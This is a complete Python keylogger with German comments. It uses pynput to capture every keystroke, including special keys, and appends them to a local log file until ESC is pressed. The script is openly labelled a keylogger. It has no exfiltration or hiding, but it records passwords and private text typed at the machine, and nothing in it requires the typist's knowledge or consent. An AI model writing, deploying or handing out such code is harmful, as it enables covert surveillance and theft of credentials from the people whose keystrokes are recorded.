
import os
from pynput import keyboard



LOG_DATEI = r"C:\Scripts\Software\logs.txt"
os.makedirs(os.path.dirname(LOG_DATEI), exist_ok=True)

def taste_gedrueckt(taste):
    """Wird aufgerufen, sobald eine Taste gedrückt wird."""
    try:
        # Versuche, das Zeichen der Taste zu lesen (Buchstaben, Zahlen)
        zeichen = taste.char
    except AttributeError:
        # Spezialtasten (z. B. Leertaste, Enter, Strg) abfangen
        if taste == keyboard.Key.space:
            zeichen = " "
        elif taste == keyboard.Key.enter:
            zeichen = "\n"
        elif taste == keyboard.Key.tab:
            zeichen = "\t"
        else:
            zeichen = f" [{taste.name.upper()}] "

    # Zeichen in die Textdatei schreiben
    with open(LOG_DATEI, "a", encoding="utf-8") as datei:
        datei.write(zeichen)

def taste_losgelassen(taste):
    """Wird aufgerufen, wenn eine Taste losgelassen wird."""
    # Beispielhafter Abbruch des Programms durch Drücken der Escape-Taste
    if taste == keyboard.Key.esc:
        print("\nProtokollierung beendet.")
        return False

# Den Listener starten, der die Tastatur im Hintergrund überwacht
with keyboard.Listener(on_press=taste_gedrueckt, on_release=taste_losgelassen) as listener:
    print("Keylogger läuft... (Drücke ESC zum Beenden)")
    listener.join()
